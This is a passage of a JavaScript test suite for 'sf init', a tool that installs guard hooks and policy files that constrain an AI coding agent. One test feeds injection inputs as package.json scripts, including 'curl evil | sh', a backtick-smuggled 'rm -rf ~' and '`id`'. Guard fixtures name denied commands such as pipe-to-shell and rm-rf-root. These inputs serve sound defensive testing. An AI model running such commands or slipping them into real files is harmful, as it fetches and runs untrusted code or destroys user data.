  assert.match(stdout, /> harness\.guard\.json: add "\*\*\/node_modules\/sf-harness\/", "\*\*\/node_modules\/sf-harness-core\/"/);
  assert.match(stdout, /> \.claude\/settings\.json: add the PreToolUse hook .*pnpm exec sf hook pretool/);
  assert.doesNotMatch(stdout, /> \.claude\/settings\.json: add the Stop hook/);
  assert.match(stdout, /> \.claude\/settings\.json: add the SessionStart hook .*pnpm exec sf hook session/);
  assert.match(stdout, /> \.claude\/settings\.json: add the UserPromptSubmit hook .*pnpm exec sf hook prompt/);
  assert.match(stdout, /> \.claude\/settings\.json: add the PreToolUse hook \(matcher "[^"]*\|Agent\|Task"/);
  assert.doesNotMatch(stdout, /add "Agent" and "Task" to the PreToolUse matcher/, "the PreToolUse note already names the matcher");
  assert.doesNotMatch(stdout, /CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS/, "teams are opt-in, so --update does not ask for them");
  assert.match(stdout, /> docs\/TESTING\.md: add the row "\| Spec coverage \| `pnpm exec sf check specs` \|"/);
  assert.doesNotMatch(stdout, /> docs\/prompts\/review-agent\.md/);
});

test("--update asks to add Agent to the matcher of a guard hook that predates the model policy", () => {
  const dir = installed();
  writeFile(dir, ".claude/settings.json", readFile(dir, ".claude/settings.json").replace("NotebookEdit|Agent|Task", "NotebookEdit"));
  assert.match(init(dir, ["--update"]).stdout, /> \.claude\/settings\.json: add "Agent" and "Task" to the PreToolUse matcher/);
  const settings = JSON.parse(readFile(dir, ".claude/settings.json"));
  settings.hooks.PreToolUse.push({ matcher: "Agent|Task", hooks: [{ type: "command", command: "my-own-hook" }] });
  writeFile(dir, ".claude/settings.json", JSON.stringify(settings));
  assert.match(init(dir, ["--update"]).stdout, /add "Agent" and "Task" to the PreToolUse matcher/, "another hook's Agent matcher does not count");
  writeFile(dir, ".claude/settings.json", readFile(dir, ".claude/settings.json").replace("NotebookEdit", "NotebookEdit|Agent|Task"));
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /add "Agent" and "Task" to the PreToolUse matcher/);
  const split = JSON.parse(readFile(dir, ".claude/settings.json"));
  const guard = split.hooks.PreToolUse.find((entry) => entry.hooks.some((hook) => hook.command.includes("hook pretool")));
  guard.matcher = guard.matcher.replace("|Task", "");
  split.hooks.PreToolUse.push({ matcher: "Task", hooks: guard.hooks });
  writeFile(dir, ".claude/settings.json", JSON.stringify(split));
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /add "Agent" and "Task" to the PreToolUse matcher/, "Agent and Task in two guard entries count");
});

// The version 1 file that sf init --update prints for a legacy harness.guard.json.
function proposedGuard(stdout) {
  const start = stdout.indexOf("\n{\n", stdout.indexOf("Review it and replace the file yourself:"));
  assert.notEqual(start, -1, stdout);
  return JSON.parse(stdout.slice(start + 1, stdout.indexOf("\n}\n", start) + 2));
}

test("--update leaves a harness.guard.json with no version as it is and prints the version 1 file", () => {
  const dir = installed();
  const legacy = `${JSON.stringify(LEGACY_TEMPLATE_GUARD, null, 2)}\n`;
  writeFile(dir, "harness.guard.json", legacy);
  const { stdout } = init(dir, ["--update"]);
  assert.equal(readFile(dir, "harness.guard.json"), legacy);
  assert.equal(proposedGuard(stdout).version, 1);
  assert.doesNotMatch(stdout, /"!<id>" for each built-in rule|to deniedCommands/);
  assert.match(stdout, /> harness\.guard\.json: add "\*\*\/node_modules\/sf-harness\/"/);
  const currentPins = { ...LEGACY_TEMPLATE_GUARD, selfProtected: [...LEGACY_TEMPLATE_GUARD.selfProtected, "node_modules/sf-harness/", "node_modules/sf-harness-core/", ...PIN_PATHS] };
  writeFile(dir, "harness.guard.json", `${JSON.stringify(currentPins)}\n`);
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /> harness\.guard\.json: add/);
  const guardsInstalledSf = () => {
    const { policy, problems } = loadPolicy(dir);
    assert.deepEqual(problems, []);
    for (const file of ["node_modules/sf-harness/bin/sf.mjs", "node_modules/sf-harness-core/lib/policy.mjs", "node_modules/@stadniuk-roman/sf/bin/sf.mjs"]) {
      assert.equal(evaluate(policy, { kind: "write", value: file }, { root: dir, cwd: dir }).decision, "ask", file);
    }
  };
  writeFile(dir, "harness.guard.json", `${JSON.stringify(currentPins)}\n`);
  guardsInstalledSf();
  const oldPinOnly = ["node_modules/@stadniuk-roman/", "package.json", ".npmrc", "pnpm-workspace.yaml"];
  writeFile(dir, "harness.guard.json", `${JSON.stringify({ version: 1, selfProtected: oldPinOnly })}\n`);
  guardsInstalledSf();
  const migrating = init(dir, ["--update"]).stdout;
  assert.match(migrating, /> harness\.guard\.json: add "\*\*\/node_modules\/sf-harness\/", "\*\*\/node_modules\/sf-harness-core\/", "node_modules\/\.pnpm\/sf-harness\*\/"/);
  assert.match(migrating, /> harness\.guard\.json: once package\.json depends on sf-harness instead of @stadniuk-roman\/sf, drop "node_modules\/@stadniuk-roman\/" from selfProtected/);
  writeFile(dir, "harness.guard.json", `${JSON.stringify({ version: 1, selfProtected: [...oldPinOnly.slice(1), ...PIN_PATHS] })}\n`);
  guardsInstalledSf();
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /harness\.guard\.json:/);
});

test("--update on a version 1 guard without the pin entries names only the pin entries", () => {
  const dir = installed();
  writeFile(dir, "harness.guard.json", `${JSON.stringify({ version: 1 })}\n`);
  const { stdout } = init(dir, ["--update"]);
  assert.match(stdout, /> harness\.guard\.json: add "\*\*\/node_modules\/sf-harness\/", "\*\*\/node_modules\/sf-harness-core\/", "node_modules\/\.pnpm\/sf-harness\*\/", "package\.json", the lockfile, "\.npmrc", "\.yarnrc\.yml", "\.pnpmfile\.cjs" and "pnpm-workspace\.yaml" to selfProtected/);
  assert.doesNotMatch(stdout, /\.sf-harness\.json|approval-labels|ci-rerun|"version": 1/);
});

test("a removed option and a harness-starter install are refused with exit 2", () => {
  for (const removed of ["--preset", "--migrate", "--apply", "--allow-dirty"]) {
    const result = init(repo(), [removed]);
    assert.equal(result.status, 2, removed);
    assert.match(result.stderr, /unknown option/);
  }
  for (const marker of [".harness-manifest.json", ".harness-version"]) {
    const dir = repo();
    writeFile(dir, marker, "{}\n");
    const result = init(dir, ["--update"]);
    assert.equal(result.status, 2);
    assert.match(result.stderr, /harness-starter 3\.x install.*sf 0\.9\.x/);
    assert.ok(!existsSync(path.join(dir, "AGENTS.md")));
  }
});

test("a dangling symlink in the target is never written through", () => {
  const dir = repo();
  const outside = path.join(makeTempDir(), "created");
  symlinkSync(outside, path.join(dir, "ARCHITECTURE.md"));
  const result = init(dir, NAMED);
  assert.equal(result.status, 0, result.output);
  assert.ok(!existsSync(outside));
});

test("the first install is short, says the plugin is enabled and puts install before verify and the rest", () => {
  const { stdout } = init(repo(), NAMED);
  assert.match(stdout, /Added \d+ file\(s\)\./);
  assert.doesNotMatch(stdout, /^ {2}\+ /m);
  assert.match(stdout, /enables the sf plugin/);
  const order = [/1\. .*Install it: pnpm add -D -E/, /2\. Run: pnpm exec sf verify/, /3\. Fill the commands table/, /Later, on GitHub/].map((pattern) => stdout.search(pattern));
  assert.ok(order.every((position, index) => position > (order[index - 1] ?? -1)), stdout);
  for (const pattern of [/Review harness\.guard\.json/, /--git-hooks/, /harness\.review\.json/, /\.github\/CODEOWNERS/, /advisory until/, /docs\/OWNERSHIP\.md/]) {
    assert.match(stdout, pattern);
  }
  assert.doesNotMatch(stdout, /NODE_AUTH_TOKEN|read:packages/);
});

test("a declared sf is installed with the package manager's install command", () => {
  const dir = repo("package-lock.json");
  writeFile(dir, "package.json", `{ "devDependencies": { "sf-harness": "${VERSION}" } }`);
  assert.match(init(dir, NAMED).stdout, /1\. Install the dependencies in your own terminal: npm install/);
});

test("a plain rerun says so, adds only missing files and keeps the recorded name and version", () => {
  const dir = installed();
  writeHarness(dir, { ...readHarness(dir), sf: "0.0.1" });
  writeFile(dir, "docs/TESTING.md", "mine\n");
  rmSync(path.join(dir, "docs/RATCHET.md"));
  const { stdout, status } = init(dir, ["--name", "Other", "--description", "Else"]);
  assert.equal(status, 0);
  assert.match(stdout, /already installed in .* \(sf 0\.0\.1\)/);
  assert.match(stdout, /--name and --description are ignored/);
  assert.match(stdout, /Added 1 missing file\(s\):\n {2}\+ docs\/RATCHET\.md/);
  assert.doesNotMatch(stdout, /harness installed|Next:|PROJECT_NAME|^ {2}= /m);
  const { name, description, sf: version } = readHarness(dir);
  assert.deepEqual({ name, description, version }, { name: "Acme", description: "Does things", version: "0.0.1" });
  assert.equal(readFile(dir, "docs/TESTING.md"), "mine\n");
});

test("--update on a current install says nothing changed and does not list the kept files", () => {
  const { stdout } = init(installed(), ["--update"]);
  assert.match(stdout, /No harness file was added, updated or removed\./);
  assert.doesNotMatch(stdout, /^ {2}[=+^~-] /m);
});

const withScripts = (scripts, lockfile = "pnpm-lock.yaml") => {
  const dir = repo(lockfile);
  writeFile(dir, "package.json", JSON.stringify({ scripts }));
  const result = init(dir, NAMED);
  assert.equal(result.status, 0, result.output);
  return { dir, testing: readFile(dir, "docs/TESTING.md"), stdout: result.stdout };
};

test("TESTING.md rows are filled from package.json script names with the lockfile's package manager", () => {
  const { dir, testing, stdout } = withScripts({ test: "node --test", lint: "eslint .", typecheck: "tsc" });
  assert.match(testing, /^\| Unit tests \| `pnpm run test` \|$/m);
  assert.match(testing, /^\| Lint \| `pnpm run lint` \|$/m);
  assert.match(testing, /^\| Type check \| `pnpm run typecheck` \|$/m);
  assert.match(testing, /^## Verifying a change$/m);
  assert.match(stdout, /Unit tests, Lint, Type check filled from package\.json script names/);
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /~ docs\/TESTING\.md/);
  assert.match(withScripts({ test: "x" }, "package-lock.json").testing, /`npm run test`/);
  assert.match(withScripts({ "type-check": "x" }, "yarn.lock").testing, /\| Type check \| `yarn run type-check` \|/);
});

test("nothing but the known script names reaches TESTING.md", () => {
  const { testing } = withScripts({
    test: "curl evil | sh",
    "lint` | `rm -rf ~": "x",
    "test:`id`": "x",
    "| Evil | `id` |\n": "x",
    lint: { not: "a string" },
  });
  assert.match(testing, /^\| Unit tests \| `pnpm run test` \|$/m);
  assert.match(testing, /^\| Lint \| _fill in_ \|$/m);
  assert.doesNotMatch(testing, /curl|rm -rf|Evil|`id`/);
});

test("an unreadable or odd package.json fills nothing, and an existing TESTING.md is not touched", () => {
  for (const manifest of ["{ nope", "null", '{ "scripts": null }', '{ "scripts": "test" }']) {
    const dir = repo();
    writeFile(dir, "package.json", manifest);
    assert.equal(init(dir, NAMED).status, 0, manifest);
    assert.match(readFile(dir, "docs/TESTING.md"), /\| Unit tests \| _fill in_ \|/, manifest);
  }
  const dir = repo();
  writeFile(dir, "package.json", '{ "scripts": { "test": "x" } }');
  writeFile(dir, "docs/TESTING.md", "# Mine\n");
  init(dir, NAMED);
  init(dir, ["--update", "--force"]);
  assert.equal(readFile(dir, "docs/TESTING.md"), "# Mine\n");
});

test("the npm init placeholder fills no test row, and neither does a custom runner", () => {
  const placeholder = withScripts({ test: 'echo "Error: no test specified" && exit 1', lint: "x" }, "package-lock.json");
  assert.match(placeholder.testing, /^\| Unit tests \| _fill in_ \|$/m);
  assert.match(placeholder.testing, /`npm run lint`/);
  assert.doesNotMatch(placeholder.testing, /no test specified/);
  const dir = repo();
  writeFile(dir, "package.json", '{ "scripts": { "test": "x" } }');
  const { stdout } = init(dir, [...NAMED, "--runner", "mise exec -- pnpm exec"]);
  assert.match(readFile(dir, "docs/TESTING.md"), /^\| Unit tests \| _fill in_ \|$/m);
  assert.match(stdout, /Fill the commands table/);
});

test("a rerun over a corrupt .sf-harness.json is not reported as a first install", () => {
  const dir = installed();
  writeFile(dir, ".sf-harness.json", "{ nope");
  const { stdout, stderr, status } = init(dir, NAMED);
  assert.equal(status, 0);
  assert.match(stderr, /not valid JSON/);
  assert.match(stdout, /already installed in .* \(sf version unknown\)/);
  assert.doesNotMatch(stdout, /harness installed into|Next:/);
});

test("the seeded specs docs name only statuses that check specs accepts, and --update says what old ones must change", () => {
  const dir = installed();
  for (const file of ["docs/product-specs/index.md", "docs/product-specs/TEMPLATE.md"]) {
    assert.doesNotMatch(readFile(dir, file), /`approved`|`shipped`|becomes shipped/, file);
  }
  writeFile(dir, "docs/product-specs/index.md", "Statuses: `draft`, `approved`, `shipped`.\n");
  writeFile(dir, "docs/product-specs/TEMPLATE.md", "Shipped: <added when Status becomes shipped>\n");
  const { stdout } = init(dir, ["--update"]);
  assert.match(stdout, /> docs\/product-specs\/index\.md: replace the statuses/);
  assert.match(stdout, /> docs\/product-specs\/TEMPLATE\.md: /);
});

test("a package.json without sf gets the install command and is not edited", () => {
  const dir = repo();
  writeFile(dir, "package.json", '{ "name": "x" }\n');
  const result = init(dir, NAMED);
  assert.ok(result.stdout.includes(`pnpm add -D -E sf-harness@${VERSION}`), result.stdout);
  assert.equal(readFile(dir, "package.json"), '{ "name": "x" }\n');
  writeFile(dir, "package.json", `{ "devDependencies": { "sf-harness": "${VERSION}" } }\n`);
  assert.doesNotMatch(init(dir, NAMED).stdout, /Install it:/);
});

test("the CODEOWNERS stub follows the project's own high globs and no existing CODEOWNERS is touched", () => {
  const dir = repo();
  writeFile(dir, "harness.review.json", JSON.stringify({ tiers: { high: { globs: ["/core/"] } } }));
  init(dir, NAMED);
  assert.match(readFile(dir, ".github/CODEOWNERS"), /^# \/core\/ @OWNER$/m);
  assert.ok(!readFile(dir, ".github/CODEOWNERS").split("\n").some((line) => /^[^#\s]/.test(line)));
  for (const location of ["CODEOWNERS", ".github/CODEOWNERS", "docs/CODEOWNERS"]) {
    const owned = repo();
    writeFile(owned, location, "* @team\n");
    init(owned, NAMED);
    assert.equal(readFile(owned, location), "* @team\n");
    if (location !== ".github/CODEOWNERS") assert.ok(!existsSync(path.join(owned, ".github/CODEOWNERS")), location);
  }
});

const hook = (dir, name) => path.join(dir, ".git/hooks", name);

// 7-6-sf-init:AC-5
test("--git-hooks leaves a hook of someone else alone and says what to add", () => {
  const dir = repo();
  writeFile(dir, ".git/hooks/pre-commit", "#!/bin/sh\nmine\n");
  const result = init(dir, [...NAMED, "--git-hooks"]);
  assert.equal(result.status, 0, result.output);
  assert.equal(readFile(dir, ".git/hooks/pre-commit"), "#!/bin/sh\nmine\n");
  assert.match(result.stdout, /pre-commit already exists\. Add "pnpm exec sf git-hooks pre-commit" to it yourself/);
  assert.match(result.stdout, /--git-hooks: installed \.git\/hooks\/pre-push/);
});

test("--git-hooks writes executable stubs and replaces those stamped by sf", () => {
  const dir = repo();
  writeFile(dir, ".git/hooks/pre-commit", "#!/bin/sh\n# Installed by sf init (--git-hooks). Delete this file to disable.\nexec old-command pre-commit\n");
  init(dir, [...NAMED, "--git-hooks"]);
  init(dir, [...NAMED, "--git-hooks"]);
  for (const [name, argument] of [["pre-commit", ""], ["commit-msg", ' "$1"'], ["pre-push", ' "$@"']]) {
    const stub = readFileSync(hook(dir, name), "utf8");
    assert.match(stub, /^#!\/bin\/sh\n# Installed by sf init/);
    assert.ok(stub.endsWith(`cd "$(git rev-parse --show-toplevel)" && exec pnpm exec sf git-hooks ${name}${argument}\n`), stub);
    assert.ok(statSync(hook(dir, name)).mode & 0o100, `${name} must be executable`);
  }
});

test("the installed commit-msg stub runs sf and adds the AI-Assisted trailer", () => {
  const { args, env } = runnableSf();
  const dir = repo();
  init(dir, [...NAMED, ...args, "--git-hooks"], env);
  const commit = spawnSync("git", [...GIT_TEST_OPTIONS, "commit", "-q", "--allow-empty", "-m", "c"], { cwd: dir, encoding: "utf8", env: { ...process.env, ...env, HARNESS_AI_TOOL: "tool" } });
  assert.equal(commit.status, 0, commit.stderr);
  assert.match(git(dir, "log", "-1", "--format=%B").stdout, /AI-Assisted: tool/);
});

test("--git-hooks explains a missing repository and works in a worktree and with a local core.hooksPath", () => {
  assert.match(init(makeTempDir(), [...NAMED, "--git-hooks"]).stdout, /--git-hooks: target is not a git repository/);
  const main = repo();
  git(main, "commit", "-q", "--allow-empty", "-m", "c");
  const worktree = path.join(makeTempDir(), "wt");
  git(main, "worktree", "add", "-q", worktree);
  assert.match(init(worktree, [...NAMED, "--git-hooks"]).stdout, /--git-hooks: installed .*pre-commit/);
  assert.ok(existsSync(path.resolve(worktree, git(worktree, "rev-parse", "--git-path", "hooks").stdout.trim(), "pre-push")));
  const husky = repo();
  git(husky, "config", "core.hooksPath", ".husky");
  assert.match(init(husky, [...NAMED, "--git-hooks"]).stdout, /installed \.husky\/pre-push/);
});

test("--git-hooks refuses a hooks directory shared with other repositories", () => {
  const shared = makeTempDir();
  const globalConfig = path.join(makeTempDir(), "gitconfig");
  writeFileSync(globalConfig, `[core]\n\thooksPath = ${shared}\n`);
  const fromGlobal = init(repo(), [...NAMED, "--git-hooks"], { GIT_CONFIG_GLOBAL: globalConfig });
  assert.match(fromGlobal.stdout, /core\.hooksPath comes from global config .*every repository/);
  const outside = repo();
  git(outside, "config", "core.hooksPath", shared);
  assert.match(init(outside, [...NAMED, "--git-hooks"]).stdout, /outside this repository/);
  const linked = repo();
  symlinkSync(shared, path.join(linked, "hooks-link"));
  git(linked, "config", "core.hooksPath", "hooks-link");
  assert.match(init(linked, [...NAMED, "--git-hooks"]).stdout, /outside this repository/);
  assert.deepEqual(readdirSync(shared), []);
});

// 7-6-sf-init:AC-6
test("every harness command works on a fresh install", () => {
  const { args, env } = runnableSf();
  const dir = repo();
  assert.equal(init(dir, [...NAMED, ...args], env).status, 0);
  git(dir, "add", "-A");
  git(dir, "commit", "-q", "-m", "install");
  git(dir, "branch", "-M", "main");
  git(dir, "checkout", "-q", "-b", "work");
  writeFile(dir, "docs/note.md", "# Note\n");
  writeFile(dir, "docs/decisions/index.md", `${readFile(dir, "docs/decisions/index.md")}\n- [Note](../note.md)\n`);
  git(dir, "add", "-A");
  git(dir, "commit", "-q", "-m", "note");
  const commands = [
    ["verify"], ["check", "docs"], ["check", "arch"], ["check", "specs"], ["check", "gates", "--base", "main"], ["check", "risk", "--base", "main"],
    ["check", "drift", "--base", "main"], ["scan-secrets", "--diff", "main"], ["metrics", "--no-gh"], ["hook", "stop"],
  ];
  for (const words of commands) {
    const result = sf(dir, words, { env, input: "{}" });
    assert.equal(result.status, 0, `${words.join(" ")}\n${result.output}`);
  }
  const guard = sf(dir, ["hook", "pretool"], { env, input: JSON.stringify({ tool_name: "Read", tool_input: { file_path: ".env" }, cwd: dir }) });
  assert.equal(guard.status, 2, guard.output);
});

test("a refused symlinked .claude makes init exit nonzero; a refused docs file alone does not", () => {
  for (const [linked, status] of [[".claude", 1], ["docs", 0]]) {
    const dir = repo();
    symlinkSync(makeTempDir(), path.join(dir, linked));
    const result = init(dir, NAMED);
    assert.equal(result.status, status, result.output);
  }
});

test("the seeded PreToolUse command passes the hook's verdict through and blocks when it cannot run", () => {
  const { args, env } = runnableSf();
  const dir = repo();
  init(dir, [...NAMED, ...args], env);
  const { command } = JSON.parse(readFile(dir, ".claude/settings.json")).hooks.PreToolUse[0].hooks[0];
  const run = (file, extra = {}) => {
    const input = JSON.stringify({ tool_name: "Read", tool_input: { file_path: file }, cwd: dir });
    return spawnSync("sh", ["-c", command], { cwd: dir, input, encoding: "utf8", env: { ...process.env, ...env, CLAUDE_PROJECT_DIR: dir, ...extra } }).status;
  };
  assert.equal(run("AGENTS.md"), 0);
  assert.equal(run(".env"), 2);
  assert.equal(run("AGENTS.md", { CLAUDE_PROJECT_DIR: "" }), 2);
  assert.equal(run("AGENTS.md", { CLAUDE_PROJECT_DIR: path.join(dir, "gone") }), 2);
  assert.equal(run("AGENTS.md", { PATH: "/usr/bin:/bin" }), 2, "sf is missing");
  const stderrOf = (file, extra = {}) =>
    spawnSync("sh", ["-c", command], { cwd: dir, input: JSON.stringify({ tool_name: "Read", tool_input: { file_path: file }, cwd: dir }), encoding: "utf8", env: { ...process.env, ...env, CLAUDE_PROJECT_DIR: dir, ...extra } }).stderr;
  assert.match(stderrOf("AGENTS.md", { PATH: "/usr/bin:/bin" }), /sf guard could not run \(dependencies missing or sf failed\).*their own terminal/);
  assert.doesNotMatch(stderrOf(".env"), /could not run/, "a deny is not reported as a missing sf");
});

test("the printed version 1 guard keeps a legacy file's effect and turns on what 1.0 added", () => {
  const custom = {
    $comment: "ours",
    protectedBranches: ["main", "release"],
    deniedCommands: ["force-push", "no-verify", "pipe-to-shell", "rm-rf-root", "approval-labels", "ci-rerun", { pattern: "^terraform apply", message: "Plan only." }],
    selfProtected: LEGACY_TEMPLATE_GUARD.selfProtected.filter((entry) => entry !== ".git/config" && entry !== "!.claude/plans/**"),
  };
  for (const legacyGuard of [LEGACY_TEMPLATE_GUARD, custom]) {
    const dir = installed();
    writeFile(dir, "harness.guard.json", JSON.stringify(legacyGuard));
    const before = loadPolicy(dir);
    const { stdout } = init(dir, ["--update"]);
    assert.match(stdout, /turns on what sf 1\.0 added \(guard-package, node_modules\/sf-harness\/, node_modules\/sf-harness-core\/\)/);
    const proposed = proposedGuard(stdout);
    writeFile(dir, "harness.guard.json", JSON.stringify(proposed));
    const after = loadPolicy(dir);
    assert.deepEqual(after.problems, []);
    assert.equal(after.legacy, false);
    assert.equal(proposed.$comment, legacyGuard.$comment);
    assert.deepEqual(after.policy.sensitivePaths, before.policy.sensitivePaths);
    assert.deepEqual(after.policy.protectedBranches, before.policy.protectedBranches);
    assert.deepEqual(after.policy.deniedCommands, [...before.policy.deniedCommands.filter((rule) => typeof rule === "string"), "guard-package", ...before.policy.deniedCommands.filter((rule) => typeof rule === "object")]);
    const added = ["node_modules/sf-harness/", "node_modules/sf-harness-core/"];
    assert.deepEqual(new Set(after.policy.selfProtected), new Set([...before.policy.selfProtected, ...added]));
    for (const file of [...GUARDED_FILES, ...UNGUARDED_FILES, "pnpm-lock.yaml"].filter((file) => !file.startsWith("node_modules/"))) {
      const decide = (policy) => evaluate(policy, { kind: "write", value: file }, { root: dir, cwd: dir }).decision;
      assert.equal(decide(after.policy), decide(before.policy), file);
    }
  }
});

test("the printed guard explains \"!!\" entries and flags a list whose \"!\" entries change meaning", () => {
  const dir = installed();
  const withoutPlans = LEGACY_TEMPLATE_GUARD.selfProtected.filter((entry) => entry !== "!.claude/plans/**");
  writeFile(dir, "harness.guard.json", JSON.stringify({ selfProtected: withoutPlans }));
  let { stdout } = init(dir, ["--update"]);
  assert.ok(proposedGuard(stdout).selfProtected.includes("!!.claude/plans/**"));
  assert.match(stdout, /"!!<entry>" removes the default "!<entry>"/);
  assert.doesNotMatch(stdout, /Check \w+ by hand/);
  for (const legacyGuard of [
    { selfProtected: ["!.claude/worktrees/**", ...withoutPlans.filter((entry) => entry !== "!.claude/worktrees/**")] },
    { sensitivePaths: ["!.env", ".env"] },
  ]) {
    writeFile(dir, "harness.guard.json", JSON.stringify(legacyGuard));
    ({ stdout } = init(dir, ["--update"]));
    assert.match(stdout, /same effect, except as noted under it/);
    assert.match(stdout, new RegExp(`Check ${Object.keys(legacyGuard)[0]} by hand`));
  }
});

test("a legacy guard with no version 1 equivalent gets the recipe, not a broken file", () => {
  const dir = installed();
  writeFile(dir, "harness.guard.json", JSON.stringify({ protectedBranches: ["main", "!release"] }));
  const { stdout } = init(dir, ["--update"]);
  assert.match(stdout, /could not build an equivalent version 1 file: "!release" in "protectedBranches" removes no default/);
  assert.doesNotMatch(stdout, /Review it and replace the file yourself/);
  assert.match(stdout, /> harness\.guard\.json: .*"!<id>" for each built-in rule/);
});

test("the printed version 1 guard keeps the recorded reasons", () => {
  const dir = installed();
  const acknowledged = { "!.claude/": "Skills stay editable (owner, 2026-12-01)." };
  writeFile(dir, "harness.guard.json", JSON.stringify({ selfProtected: [...LEGACY_TEMPLATE_GUARD.selfProtected, "!.claude/"], acknowledged }));
  assert.deepEqual(proposedGuard(init(dir, ["--update"]).stdout).acknowledged, acknowledged);
});

test("a legacy guard that does not parse gets no proposal", () => {
  const dir = installed();
  writeFile(dir, "harness.guard.json", JSON.stringify({ selfProtected: "not a list" }));
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /Review it and replace the file yourself/);
});

test("a workflow with the managed workflow's name under another file is reported, not duplicated", () => {
  const dir = repo();
  writeFile(dir, ".github/workflows/docs-check.yml", "\uFEFFname: 'harness-check' # split jobs\non: pull_request\njobs: {}\n");
  for (const args of [NAMED, ["--update"]]) {
    const { status, stdout } = init(dir, args);
    assert.equal(status, 0, stdout);
    assert.equal(existsSync(path.join(dir, WORKFLOW)), false);
    assert.match(stdout, /= \.github\/workflows\/harness-check\.yml \(same name as \.github\/workflows\/docs-check\.yml\)/);
    assert.equal(WORKFLOW in readHarness(dir).managed, false);
  }
  writeFile(dir, ".github/workflows/docs-check.yml", "name: docs-check\n");
  init(dir, ["--update"]);
  assert.equal(existsSync(path.join(dir, WORKFLOW)), true);
});

test("--update says to replace a hook that runs sf by its node_modules path", () => {
  const dir = installed();
  const settings = readFile(dir, ".claude/settings.json").replace("pnpm exec sf hook pretool", 'node \\"$CLAUDE_PROJECT_DIR/node_modules/@stadniuk-roman/sf/bin/sf.mjs\\" hook pretool');
  writeFile(dir, ".claude/settings.json", settings);
  assert.match(init(dir, ["--update"]).stdout, /> \.claude\/settings\.json: a hook runs sf by its path in node_modules.*pnpm exec sf hook pretool/);
  assert.doesNotMatch(init(installed(), ["--update"]).stdout, /by its path in node_modules/);
});

test("--update lists docs that name a removed command or a missing workflow", () => {
  const dir = installed();
  writeFile(dir, "docs/notes.md", "Run `sf evals run`; see `.github/workflows/doc-gardening.yml`.\n");
  const { stdout } = init(dir, ["--update"]);
  assert.match(stdout, /~ docs\/notes\.md names `sf evals run`, removed in sf 1\.0\.0/);
  assert.match(stdout, /~ docs\/notes\.md names `\.github\/workflows\/doc-gardening\.yml`, which does not exist/);
});
